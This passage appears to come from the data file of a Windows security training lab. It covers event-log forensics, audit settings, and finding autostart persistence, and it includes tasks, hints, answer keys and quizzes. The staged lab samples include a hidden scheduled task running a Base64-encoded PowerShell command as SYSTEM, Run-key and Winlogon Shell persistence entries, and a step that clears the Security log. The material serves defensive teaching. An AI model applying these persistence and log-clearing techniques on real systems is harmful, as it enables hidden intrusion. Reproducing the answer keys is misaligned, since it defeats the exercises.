Who?",detailHtml:"Even that leaves an event: 1102."},{id:"aud",title:"Windows does not record which programs are started. Switch it on: `Process Creation`",type:"simulated_state",condition:"audited(Process Creation, Success)",see:{t:"Record more",id:"s-record-more"},near:[{k:"cmd",re:'^auditpol \\/set.*process creation"?\\s*$',fl:"i",html:"And what should happen? Add <code>/success:enable</code>."}],hints:["Look at the list first: <code>auditpol /get /category:*</code>.","Two parts: <code>/subcategory:&quot;Process Creation&quot;</code> and <code>/success:enable</code>.","<code>auditpol /set /subcategory:&quot;Process Creation&quot; /success:enable</code>"],learnHtml:"Something important is missing in this log: which <strong>programs</strong> the attacker started. Windows does not record it unless you ask. <code>auditpol</code> shows and changes what is recorded.",answer:{cmds:['[psadmin] auditpol /set /subcategory:"Process Creation" /success:enable']},titleHtml:"Windows does not record which programs are started. Switch it on: <code>Process Creation</code>"},{id:"cmdl",title:"Record the command lines as well, start any program, and find its event 4688",detail:"The switch is in the registry. The lesson has the line.",type:"simulated_state",condition:"reg(HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\Audit, ProcessCreationIncludeCmdLine_Enabled, 1) && typed(/4688/) || reg(HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\Audit, ProcessCreationIncludeCmdLine_Enabled, 1) && ev-open == 4688",see:{t:"Record more",id:"s-record-more"},near:[{k:"if",cond:"reg(HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\Audit, ProcessCreationIncludeCmdLine_Enabled, 1)",html:"The switch is on. Start <code>ipconfig</code>, then look for event 4688."}],hints:["First make the key and set the value to 1. The three lines are in the lesson, under Record more.","Then start a program, for example <code>ipconfig</code>, and look for <code>Id=4688</code> in the Security log.","<code>$k = &#39;HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\Audit&#39;</code>, <code>New-Item $k -Force</code>, <code>Set-ItemProperty $k ProcessCreationIncludeCmdLine_Enabled 1 -Type DWord</code>, <code>ipconfig</code>, then <code>Get-WinEvent -FilterHashtable @{LogName=&#39;Security&#39;; Id=4688} -MaxEvents 1 | Format-List</code>."],learnHtml:"&quot;powershell.exe was started&quot; helps nobody. The <strong>command line</strong> tells you what it did. This switch is a number in the registry. Then start something, and look at your own event.",answer:{cmds:["[psadmin] $k = 'HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\Audit'","[psadmin] New-Item $k -Force","[psadmin] Set-ItemProperty $k ProcessCreationIncludeCmdLine_Enabled 1 -Type DWord","[psadmin] ipconfig","[psadmin] Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4688} -MaxEvents 1 | Format-List"]},titleHtml:"Record the command lines as well, start any program, and find its event 4688",detailHtml:"The switch is in the registry. The lesson has the line."},{id:"sbl",title:"Let PowerShell write down every command it runs: script block logging, event 4104",type:"simulated_state",condition:"reg(HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging, EnableScriptBlockLogging, 1)",see:{t:"Record more",id:"s-record-more"},near:[],hints:["It works like the last task, with another key: <code>...\\PowerShell\\ScriptBlockLogging</code>.","The value is called <code>EnableScriptBlockLogging</code>.","<code>$k = &#39;HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging&#39;</code>, <code>New-Item $k -Force</code>, <code>Set-ItemProperty $k EnableScriptBlockLogging 1 -Type DWord</code>"],learnHtml:"PowerShell can write down every block of code before it runs, even if it was hidden with Base64. This is <strong>script block logging</strong>, and it has solved many cases. It is another switch in the registry.",answer:{cmds:["[psadmin] $k = 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging'","[psadmin] New-Item $k -Force","[psadmin] Set-ItemProperty $k EnableScriptBlockLogging 1 -Type DWord"]},titleHtml:"Let PowerShell write down every command it runs: script block logging, event 4104"}],flags:[],quiz:[{id:"q1",prompt:"Which event is a successful sign-in?",options:["4625","1102","4624","7045"],correct:2,explanation:"4624 is success, 4625 is failure. Everybody who works with Windows logs knows these two by heart.",promptHtml:"Which event is a successful sign-in?",optionsHtml:["4625","1102","4624","7045"],explHtml:"4624 is success, 4625 is failure. Everybody who works with Windows logs knows these two by heart."},{id:"q2",prompt:"Logon type 10 means that somebody signed in...",options:["as a service","through a shared folder","with Remote Desktop","at the keyboard"],correct:2,explanation:"2 is at the keyboard, 3 over the network, 5 a service, 7 unlocking, 10 Remote Desktop.",promptHtml:"Logon type 10 means that somebody signed in...",optionsHtml:["as a service","through a shared folder","with Remote Desktop","at the keyboard"],explHtml:"2 is at the keyboard, 3 over the network, 5 a service, 7 unlocking, 10 Remote Desktop."},{id:"q3",prompt:"Many failed sign-ins for one account, then one success, from the same address. What is the likely story?",options:["A slow keyboard","Somebody guessed the password","A Windows update","A backup"],correct:1,explanation:"This is brute force. One password tried on many accounts would be password spraying, which is harder to see.",promptHtml:"Many failed sign-ins for one account, then one success, from the same address. What is the likely story?",optionsHtml:["A slow keyboard","Somebody guessed the password","A Windows update","A backup"],explHtml:"This is brute force. One password tried on many accounts would be password spraying, which is harder to see."},{id:"q4",prompt:"An attacker with administrator rights can delete the local logs. What helps?",options:["Nothing","Sending the events to another computer at once","A longer password","Hiding the Event Viewer"],correct:1,explanation:"Windows can forward events, and so can agents of a SIEM. What has already left the computer cannot be deleted there.",promptHtml:"An attacker with administrator rights can delete the local logs. What helps?",optionsHtml:["Nothing","Sending the events to another computer at once","A longer password","Hiding the Event Viewer"],explHtml:"Windows can forward events, and so can agents of a SIEM. What has already left the computer cannot be deleted there."},{id:"q5",prompt:"Why should you filter with `-FilterHashtable` instead of `Where-Object`?",options:["It needs no rights","The log service searches by itself and sends only the matches, which is much faster","`Where-Object` does not know events","It looks nicer"],correct:1,explanation:"With Where-Object, every event is read first. In a real Security log with millions of events, that is the difference between seconds and minutes.",promptHtml:"Why should you filter with <code>-FilterHashtable</code> instead of <code>Where-Object</code>?",optionsHtml:["It needs no rights","The log service searches by itself and sends only the matches, which is much faster","<code>Where-Object</code> does not know events","It looks nicer"],explHtml:"With Where-Object, every event is read first. In a real Security log with millions of events, that is the difference between seconds and minutes."}],groups:[{title:"Find the logs",checks:["list","new","deny"]},{title:"What happened last night?",checks:["count","ip","type","gui","in","acc","grp"]},{title:"Cover your tracks",checks:["clr"]},{title:"Record more",checks:["aud","cmdl","sbl"]}],walk:`<ol>
<li><code>Get-WinEvent -ListLog *</code></li>
<li><code>Get-WinEvent -LogName System -MaxEvents 10</code></li>
<li>Normal window: <code>Get-WinEvent -LogName Security -MaxEvents 10</code> is refused</li>
<li>Administrator: <code>(Get-WinEvent -FilterHashtable @{LogName=&#39;Security&#39;; Id=4625}).Count</code>: 23</li>
<li><code>... -MaxEvents 1 | Format-List</code>: 10.20.4.66</li>
<li>In the same event: Logon Type 3</li>
<li>Event Viewer, Security, Action, Filter Current Log..., Event IDs 4625</li>
<li><code>Get-WinEvent -FilterHashtable @{LogName=&#39;Security&#39;; Id=4624; IpAddress=&#39;10.20.4.66&#39;}</code>: 02:31</li>
<li><code>Get-WinEvent -FilterHashtable @{LogName=&#39;Security&#39;; Id=4720} | Format-List</code>: helpdesk2</li>
<li>The same with 4732: Administrators</li>
<li>The same with 1102: martin</li>
<li><code>auditpol /set /subcategory:&quot;Process Creation&quot; /success:enable</code></li>
<li>The two lines for the command line, then <code>ipconfig</code>, then <code>Get-WinEvent -FilterHashtable @{LogName=&#39;Security&#39;; Id=4688} -MaxEvents 1 | Format-List</code></li>
<li>The two lines for script block logging</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>Which logs exist, and what they hold</li>
<li>How to search them in seconds</li>
<li>The event numbers that matter in security</li>
<li>How to switch on recording that is off by default</li>
</ul>
<h2 id="s-the-logs">The logs</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Log</th>
<th>Holds</th>
</tr>
</thead>
<tbody><tr>
<td><strong>System</strong></td>
<td>Windows itself: services, drivers, restarts, updates</td>
</tr>
<tr>
<td><strong>Application</strong></td>
<td>Programs</td>
</tr>
<tr>
<td><strong>Security</strong></td>
<td>Sign-ins, accounts, rights. Only administrators may read it</td>
</tr>
<tr>
<td>Setup</td>
<td>Installation of Windows parts</td>
</tr>
<tr>
<td>Microsoft-Windows-PowerShell/Operational</td>
<td>What PowerShell did</td>
</tr>
<tr>
<td>Microsoft-Windows-Windows Defender/Operational</td>
<td>What the virus protection found</td>
</tr>
</tbody></table></div>
<p>There are hundreds more under &quot;Applications and Services&quot;. The files are in <code>C:\\Windows\\System32\\winevt\\Logs</code> and end with <code>.evtx</code>.</p>
<p>Each event has a time, a source, a level, and a number: the <strong>Event ID</strong>. The number tells you what happened.</p>
<h2 id="s-search-with-powershell">Search with PowerShell</h2>
<pre><code>Get-WinEvent -ListLog *
Get-WinEvent -LogName System -MaxEvents 10
Get-WinEvent -FilterHashtable @{LogName=&#39;Security&#39;; Id=4625}
</code></pre>
<p>The filter in <code>@{...}</code> is a <strong>hashtable</strong>: names with values, separated by semicolons. It is fast, because the log service does the searching.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>In the filter</th>
<th>Example</th>
</tr>
</thead>
<tbody><tr>
<td><code>LogName</code></td>
<td><code>&#39;Security&#39;</code></td>
</tr>
<tr>
<td><code>Id</code></td>
<td><code>4625</code>, or several: <code>4624,4625</code></td>
</tr>
<tr>
<td><code>StartTime</code>, <code>EndTime</code></td>
<td><code>(Get-Date).AddHours(-12)</code></td>
</tr>
<tr>
<td><code>Level</code></td>
<td><code>2</code> for errors, <code>3</code> for warnings</td>
</tr>
<tr>
<td>a field of the event</td>
<td><code>TargetUserName=&#39;paige&#39;</code>, <code>IpAddress=&#39;10.20.4.66&#39;</code></td>
</tr>
</tbody></table></div>
<p>A table shows only the first line of the message. For everything, add <code>| Format-List</code>:</p>
<pre><code>Get-WinEvent -FilterHashtable @{LogName=&#39;Security&#39;; Id=4625} -MaxEvents 1 | Format-List
</code></pre>
<p>The details are also in <code>Properties</code>, as a list. So you can group them:</p>
<pre><code>... | ForEach-Object { $_.Properties[4].Value } | Group-Object
</code></pre>
<p>The <strong>Event Viewer</strong> (<code>eventvwr.msc</code>) shows the same with the mouse. <strong>Action &gt; Filter Current Log...</strong> takes the same numbers, ranges like <code>4720-4726</code>, and a minus sign to leave numbers out. <strong>Find...</strong> searches the text.</p>
<h2 id="s-numbers-to-know">Numbers to know</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>ID</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td><strong>4624</strong></td>
<td>Somebody signed in</td>
</tr>
<tr>
<td><strong>4625</strong></td>
<td>A sign-in failed</td>
</tr>
<tr>
<td>4648</td>
<td>Sign-in with other credentials, for example <code>runas</code></td>
</tr>
<tr>
<td>4672</td>
<td>The person who signed in has administrator rights</td>
</tr>
<tr>
<td><strong>4688</strong></td>
<td>A program was started. Off by default</td>
</tr>
<tr>
<td>4698</td>
<td>A scheduled task was created</td>
</tr>
<tr>
<td><strong>4720</strong></td>
<td>An account was created</td>
</tr>
<tr>
<td>4724, 4725, 4726</td>
<td>Password reset, account disabled, account deleted</td>
</tr>
<tr>
<td><strong>4732</strong></td>
<td>Somebody was added to a local group</td>
</tr>
<tr>
<td>4740</td>
<td>An account was locked</td>
</tr>
<tr>
<td><strong>1102</strong></td>
<td>The Security log was cleared</td>
</tr>
<tr>
<td>7045 (System)</td>
<td>A service was installed</td>
</tr>
<tr>
<td>4104 (PowerShell)</td>
<td>The text of a PowerShell script</td>
</tr>
</tbody></table></div>
<h2 id="s-logon-types">Logon types</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Type</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td>2</td>
<td>At the keyboard</td>
</tr>
<tr>
<td>3</td>
<td>Over the network: shared folders, printers</td>
</tr>
<tr>
<td>4, 5</td>
<td>A scheduled task, a service</td>
</tr>
<tr>
<td>7</td>
<td>The screen was unlocked</td>
</tr>
<tr>
<td>10</td>
<td>Remote Desktop</td>
</tr>
</tbody></table></div>
<p>A sign-in of type 3 at two o&#39;clock in the morning is a different story than type 2 at nine.</p>
<h2 id="s-two-patterns-of-guessing">Two patterns of guessing</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Name</th>
<th>Looks like</th>
</tr>
</thead>
<tbody><tr>
<td><strong>Brute force</strong></td>
<td>Many failures for one account, in a short time</td>
</tr>
<tr>
<td><strong>Password spraying</strong></td>
<td>One failure for each of many accounts, then a pause</td>
</tr>
</tbody></table></div>
<p>Look for the success after the failures. It is the moment when the story changes from &quot;somebody tried&quot; to &quot;somebody is in&quot;.</p>
<h2 id="s-record-more">Record more</h2>
<p>Windows is modest by default. Three settings change what you can see later.</p>
<p><strong>1. Which programs were started?</strong></p>
<pre><code>auditpol /set /subcategory:&quot;Process Creation&quot; /success:enable
</code></pre>
<p><strong>2. With which command line?</strong> Without it, you only see that PowerShell was started, not what it did.</p>
<pre><code>$k = &#39;HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\Audit&#39;
New-Item $k -Force
Set-ItemProperty $k ProcessCreationIncludeCmdLine_Enabled 1 -Type DWord
</code></pre>
<p><strong>3. What did PowerShell run?</strong> This is called <strong>script block logging</strong>. It even shows text that was hidden with Base64, because PowerShell decodes it first.</p>
<pre><code>$k = &#39;HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging&#39;
New-Item $k -Force
Set-ItemProperty $k EnableScriptBlockLogging 1 -Type DWord
</code></pre>
<p>Command lines can contain passwords. So the logs need protection, too.</p>
<p><code>auditpol /get /category:*</code> shows what is recorded now. In a company, all this is set once with a group policy.</p>
<h2 id="s-the-log-itself">The log itself</h2>
<p>A log has a maximum size. When it is full, the oldest events disappear. A busy Security log may reach back only a few hours. So send events to another computer: with Windows Event Forwarding, or with the agent of a <strong>SIEM</strong>, a system that collects logs from everywhere.</p>
<p>Clearing the Security log always leaves event 1102, with a name. There is nearly never a good reason for it.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.diagnostics/get-winevent" target="_blank" rel="noopener noreferrer">Get-WinEvent</a></li>
<li><a href="https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/appendix-l--events-to-monitor" target="_blank" rel="noopener noreferrer">Events to monitor</a></li>
<li><a href="https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_logging_windows" target="_blank" rel="noopener noreferrer">Script block logging</a></li>
</ul>
`,module:"04-windows-101",rabbits:[{id:"eighteenmin",title:"The gap in the tape",story:"President Nixon recorded his own office. When the court asked for the tapes in 1973, eighteen and a half minutes were missing on one. His secretary said that she had pressed the wrong pedal by mistake. Nobody believed it, and the gap told more than words.",clue:"Clear the Security log yourself, and see what is left.",when:"log-cleared",link:["The missing minutes","https://en.wikipedia.org/wiki/Nixon_White_House_tapes"],clueHtml:"Clear the Security log yourself, and see what is left."},{id:"olympics",title:"The false flag at the Olympics",story:"During the opening of the Winter Games in 2018, the Wi-Fi, the tickets and the website went down. The malware wiped the event logs, and it carried fake clues that pointed to North Korea. It took weeks until researchers saw through it.",clue:"Look for events on the evening of 9 February 2018, when the Winter Games opened.",when:"tried(/2018-0?2-0?9|0?2\\/0?9\\/2018|9 feb\\w* 2018|feb\\w* 9,? 2018/i)",link:["Olympic Destroyer","https://en.wikipedia.org/wiki/Olympic_Destroyer"],clueHtml:"Look for events on the evening of 9 February 2018, when the Winter Games opened."},{id:"sixsixsix",title:"Event 6008",story:"Event 6008 says: the previous shutdown was unexpected. An old legend, told in many versions, is about a machine that died at the same hour every week. The answer was a cleaner, who needed the socket for the floor polisher.",clue:"Search the System log for the event that means: somebody pulled the plug.",when:"tried(/\\b6008\\b/)",link:["The story with the polisher","https://www.snopes.com/fact-check/polished-off/"],clueHtml:"Search the System log for the event that means: somebody pulled the plug."}]},{schema_version:1,id:"10-autostart",title:"Scheduled tasks and other hiding places",summary:"Let Windows work while you sleep. Then search all the places where a program can hide so that it always comes back.",track:"core",difficulty:"intermediate",estimated_minutes:50,tags:["windows","scheduled tasks","persistence","autostart","base64"],objectives:["Create and check a scheduled task","Know the places where programs start by themselves","Decode an encoded PowerShell command","Remove persistence without losing evidence"],standards:{mitre_attack:["T1053.005","T1547.001","T1547.004","T1027","T1059.001"],nist:["SP 800-61"]},lesson:"lesson.md",desktop:{machine:"win",term:"psadmin",apps:["psadmin","powershell","taskschd","regedit","files","guide"],open:["powershell"],files:[{path:"C:\\Scripts\\report.ps1",content:`# Writes a short morning report
New-Item C:\\Reports -ItemType Directory -Force | Out-Null
$s = (Get-Service | Where-Object Status -eq Running).Count
Set-Content C:\\Reports\\today.txt "Report of $env:COMPUTERNAME: $s services are running"
`,age:30,owner:"mary"},{path:"C:\\Users\\Public\\ah.exe",exe:83,strings:["SHELLSCHOOL lab sample, harmless"],age:4},{path:"C:\\ProgramData\\w.exe",exe:85,strings:["SHELLSCHOOL lab sample, harmless"],age:4},{path:"C:\\Users\\mary\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\welcome.vbs",content:`' lab sample, does nothing
`,age:4}],registry:{"HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run":{AudioHelper:"C:\\Users\\Public\\ah.exe"},"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon":{Shell:"explorer.exe, C:\\ProgramData\\w.exe"}},policy:{exec:{LocalMachine:"RemoteSigned"}},tasks:[{name:"Display Driver Check",path:"\\Microsoft\\Windows\\Display\\",exe:"powershell.exe",args:"-w hidden -enc IwAgAGwAYQBiACAAcwBhAG0AcABsAGUALAAgAGQAbwBlAHMAIABuAG8AdABoAGkAbgBnAC4AIABXAG8AdQBsAGQAIABsAG8AYQBkACAAaAB0AHQAcAA6AC8ALwAyADAAMwAuADAALgAxADEAMwAuADgAMAAvAGEA",user:"SYSTEM",level:"Highest",author:"WS-12\\mary",desc:"",trig:[{type:"AtLogOn"},{type:"Once",rep:60}],made:"4d",last:"30m",res:0}]},checks:[{id:"make",title:"`C:\\Scripts\\report.ps1` writes a short report. Let it run every day at 7:30, as a task called `Morning report`",type:"simulated_state",condition:"taskat(Morning report, 07:30) && taskLike(Morning report, /report\\.ps1/i)",see:{t:"A task has parts",id:"s-a-task-has-parts"},near:[{k:"if",cond:"task(Morning report) && !taskat(Morning report, 07:30)",html:"The task is there, but at another time. Make it again with <code>-At 7:30am</code> and <code>-Force</code> at the end."},{k:"if",cond:"task(Morning report) && !taskLike(Morning report, /report/)",html:"It does not run the script. The argument must be <code>-File C:\\Scripts\\report.ps1</code>. Make it again with <code>-Force</code>."},{k:"cmd",re:"register-scheduledtask(?!.*-trigger)",fl:"i",html:"When should it run? Add <code>-Trigger $t</code>."}],hints:["Look at the three lines in the lesson. They start with <code>$a =</code>, <code>$t =</code> and <code>Register-ScheduledTask</code>.","The program is <code>powershell.exe</code>, and its argument is <code>-File C:\\Scripts\\report.ps1</code>.","<code>$a = New-ScheduledTaskAction -Execute powershell.exe -Argument &quot;-File C:\\Scripts\\report.ps1&quot;</code>, <code>$t = New-ScheduledTaskTrigger -Daily -At 7:30am</code>, <code>Register-ScheduledTask &quot;Morning report&quot; -Action $a -Trigger $t</code>. The window Task Scheduler can do it as well."],learnHtml:"A <strong>scheduled task</strong> needs two things: an action (what) and a trigger (when). You build each part with its own command, keep it in a variable, and put them together at the end.",answer:{cmds:['$a = New-ScheduledTaskAction -Execute powershell.exe -Argument "-File C:\\Scripts\\report.ps1"',"$t = New-ScheduledTaskTrigger -Daily -At 7:30am",'Register-ScheduledTask "Morning report" -Action $a -Trigger $t']},titleHtml:"<code>C:\\Scripts\\report.ps1</code> writes a short report. Let it run every day at 7:30, as a task called <code>Morning report</code>"},{id:"run",title:"Do not wait until tomorrow. Run the task now, and read the report",detail:"It is written to `C:\\Reports\\today.txt`.",type:"simulated_state",condition:"task-ran == Morning report && read(/C/Reports/today.txt)",see:{t:"Look after them",id:"s-look-after-them"},near:[{k:"if",cond:"task-ran == Morning report && wexists(C:\\Reports\\today.txt)",html:"It has run. Now read the report: <code>Get-Content C:\\Reports\\today.txt</code>."},{k:"cmd",re:"start-scheduledtask morning report",fl:"i",html:"The name has a space, so it needs quotes."}],hints:["The verb is <code>Start</code>, the noun is <code>ScheduledTask</code>.","<code>Start-ScheduledTask &quot;Morning report&quot;</code>, then <code>Get-Content C:\\Reports\\today.txt</code>."],learnHtml:"Never leave a task alone that you have not seen running. You can start it by hand, at any time. The script writes its report into a file.",answer:{cmds:['Start-ScheduledTask "Morning report"',"Get-Content C:\\Reports\\today.txt"]},titleHtml:"Do not wait until tomorrow. Run the task now, and read the report",detailHtml:"It is written to <code>C:\\Reports\\today.txt</code>."},{id:"res",title:'Which number does Windows give for "it worked" as the last result?',type:"answer_submitted",prompt:"Number",accept:["0","0x0"],see:{t:"Look after them",id:"s-look-after-them"},near:[{k:"ans",v:"1",html:"That would be an error. Look at LastTaskResult."},{k:"ans",v:"267011",html:"That means that it has not run yet. Start it first."}],hints:["<code>Get-ScheduledTaskInfo</code> shows the last run, the result and the next run.","<code>Get-ScheduledTaskInfo &quot;Morning report&quot;</code>, the line LastTaskResult.","The number for success is <strong>0</strong>, as in nearly every system."],learnHtml:"A task has no window, so nobody sees when it fails. Windows keeps the last result as a number. It is the first thing to look at when something was not done.",answer:{v:"0"},titleHtml:"Which number does Windows give for &quot;it worked&quot; as the last result?"},{id:"odd",title:"One task sits among those of Microsoft, but Mary's account is its author. What is it called?",type:"answer_submitted",prompt:"Name of the task",accept:["display driver check"],see:{t:"What makes a task suspicious?",id:"s-what-makes-a-task-suspicious"},near:[{k:"ans",v:"tidebrowser update",html:"That one keeps the browser up to date, and it is not in the folder of Microsoft."},{k:"ans",v:"morning report",html:"That is your own. Look into the folder <code>\\Microsoft\\Windows\\</code>."}],hints:["Choose the interesting columns: TaskPath, TaskName, Author.","<code>Get-ScheduledTask | Select-Object TaskPath, TaskName, Author</code>. Which one in the folder of Microsoft was not made by Microsoft?","It is <strong>Display Driver Check</strong>. The author is Mary&#39;s account."],learnHtml:"Real tasks of Windows are in folders under <code>\\Microsoft\\Windows</code>, and their author is Microsoft. Attackers put theirs into the same place, because nobody reads such a long list. But the <strong>author</strong> often gives them away.",answer:{v:"display driver check"},titleHtml:"One task sits among those of Microsoft, but Mary&#39;s account is its author. What is it called?"},{id:"as",title:"As which account does it run?",type:"answer_submitted",prompt:"Account",accept:["system","nt authority\\system"],see:{t:"What makes a task suspicious?",id:"s-what-makes-a-task-suspicious"},near:[{k:"ans",v:"mary",html:"She is the author. Under which account does it run? Look at the Principal."}],hints:["Look at the property Principal of the task.","<code>(Get-ScheduledTask &quot;Display Driver Check&quot;).Principal</code>","The UserId is <strong>SYSTEM</strong>, with the highest privileges."],learnHtml:"A task can run with other rights than the person who made it. The part is called <strong>Principal</strong>. SYSTEM is the strongest account there is.",answer:{v:"system"},titleHtml:"As which account does it run?"},{id:"dec",title:"Its command is encoded with Base64. Decode it. Which address is in it?",type:"answer_submitted",prompt:"IP address",accept:["203.0.113.80","http://203.0.113.80/a","203.0.113.80/a"],see:{t:"Hidden commands",id:"s-hidden-commands"},near:[{k:"cmd",re:"encoding\\]::(utf8|ascii)",fl:"i",html:"Nearly. PowerShell uses two bytes for each character: <code>[Text.Encoding]::Unicode</code>."},{k:"cmd",re:"^powershell.*-e",fl:"i",html:"Never run it to find out what it does. This one is harmless, but the next one will not be. Decode it."}],hints:["First get the text: <code>(Get-ScheduledTask &quot;Display Driver Check&quot;).Actions.Arguments</code>. The long part behind <code>-enc</code> is the command.","Put it into a variable: <code>$a = (Get-ScheduledTask &quot;Display Driver Check&quot;).Actions.Arguments.Split(&#39; &#39;)[-1]</code>.","<code>[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($a))</code> shows the text, with <strong>203.0.113.80</strong> in it."],learnHtml:"The task starts PowerShell with <code>-w hidden</code>, so that no window opens, and with <code>-enc</code>, so that nobody can read the command. <strong>Base64</strong> is no secret, only another way of writing. Turn it back, and do not run it.",answer:{v:"203.0.113.80"},titleHtml:"Its command is encoded with Base64. Decode it. Which address is in it?"},{id:"off",title:"Stop this task from running, but keep it as evidence",type:"simulated_state",condition:"task(Display Driver Check, Disabled)",see:{t:"Clean up",id:"s-clean-up"},near:[{k:"if",cond:"notask(Display Driver Check)",html:"It is gone, and the evidence with it. Press Reset, and use <code>Disable-ScheduledTask</code>."}],hints:["The verb is <code>Disable</code>.","<code>Disable-ScheduledTask &quot;Display Driver Check&quot;</code>"],learnHtml:"The task must not run again. But it also tells a story: when it was made, by whom, what it does. So switch it off, and leave it where it is.",answer:{cmds:['Disable-ScheduledTask "Display Driver Check"']},titleHtml:"Stop this task from running, but keep it as evidence"},{id:"folder",title:"What else starts when Mary signs in? A file in her **Startup** folder does. What is it called?",type:"answer_submitted",prompt:"File",accept:["welcome.vbs","welcome"],see:{t:"Where programs hide",id:"s-where-programs-hide"},near:[{k:"ans",v:"desktop.ini",html:"Not here. List the folder <code>...\\Start Menu\\Programs\\Startup</code>."}],hints:["The folder is deep inside of AppData. In the normal window, start with <code>cd AppData\\Roaming\\Microsoft\\Windows</code>, and let Tab help you.","<code>Get-ChildItem &quot;C:\\Users\\mary\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup&quot;</code>","It is called <strong>welcome.vbs</strong>."],learnHtml:"Everything in the <strong>Startup</strong> folder starts when the person signs in. It is the oldest place of all, and it still works. A file ending with .vbs is a script.",answer:{v:"welcome.vbs"},titleHtml:"What else starts when Mary signs in? A file in her <strong>Startup</strong> folder does. What is it called?"},{id:"runk",title:"And the `Run` key of the computer? Which value starts a program from a public folder?",type:"answer_submitted",prompt:"Name of the value",accept:["audiohelper"],see:{t:"Where programs hide",id:"s-where-programs-hide"},near:[{k:"ans",v:"securityhealth",html:"That one belongs to Windows and lives in system32. Which one is in C:\\Users\\Public?"},{k:"ans",v:"mailbox",html:"That one is in Mary&#39;s own key and lives in C:\\Program Files. Look for C:\\Users\\Public."},{k:"ans",v:"ah.exe",html:"That is the program. What is the value called?"}],hints:["<code>Get-ItemProperty HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run</code>","Or all at once: <code>Get-CimInstance Win32_StartupCommand | Format-List Name, Command</code>.","<strong>AudioHelper</strong> starts <code>C:\\Users\\Public\\ah.exe</code>. Audio has never lived there."],learnHtml:"You know the <code>Run</code> key of a person. The one in <strong>HKLM</strong> is for everybody who signs in on this computer. Look at the folder of each program.",answer:{v:"audiohelper"},titleHtml:"And the <code>Run</code> key of the computer? Which value starts a program from a public folder?"},{id:"clean",title:"Remove both: the file and the value",type:"simulated_state",condition:"wgone(C:\\Users\\mary\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\welcome.vbs) && noreg(HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run, AudioHelper) && reg(HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run, SecurityHealth)",see:{t:"Clean up",id:"s-clean-up"},near:[{k:"if",cond:"noregkey(HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run)",html:"The whole key is gone, with the entry of Windows. Press Reset and use <code>Remove-ItemProperty</code>."},{k:"if",cond:"noreg(HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run, AudioHelper)",html:"The value is gone. Now the file in the Startup folder."},{k:"if",cond:"wgone(C:\\Users\\mary\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\welcome.vbs)",html:"The file is gone. Now the value AudioHelper: <code>Remove-ItemProperty</code>."}],hints:["A file goes with <code>Remove-Item</code>, a value with <code>Remove-ItemProperty</code>.","The path of the file has spaces, so put it in quotes.","<code>Remove-Item &quot;C:\\Users\\mary\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\welcome.vbs&quot;</code>, <code>Remove-ItemProperty HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run AudioHelper</code>"],learnHtml:"Remove exactly these two. The value SecurityHealth next to it belongs to Windows and must stay. In a real case, you would export the key and keep a copy of the file first.",answer:{cmds:['Remove-Item "C:\\Users\\mary\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\welcome.vbs"',"Remove-ItemProperty HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run AudioHelper"]},titleHtml:"Remove both: the file and the value"},{id:"shell",title:"The value `Shell` under `Winlogon` starts the desktop. Which second program does it start here?",type:"answer_submitted",prompt:"Program",accept:["C:\\ProgramData\\w.exe","w.exe"],see:{t:"Where programs hide",id:"s-where-programs-hide"},near:[{k:"ans",v:"explorer.exe",html:"That one is right. What stands behind the comma?"}],hints:["The key is <code>HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon</code>. Mind the space, and use quotes.","<code>(Get-ItemProperty &#39;HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon&#39;).Shell</code>","Behind the comma stands <strong>C:\\ProgramData\\w.exe</strong>."],learnHtml:"After the sign-in, Windows starts the program in the value <strong>Shell</strong>. That is the desktop, explorer.exe. If there is a comma, it starts what comes after it as well. Few people look here.",answer:{v:"C:\\ProgramData\\w.exe"},titleHtml:"The value <code>Shell</code> under <code>Winlogon</code> starts the desktop. Which second program does 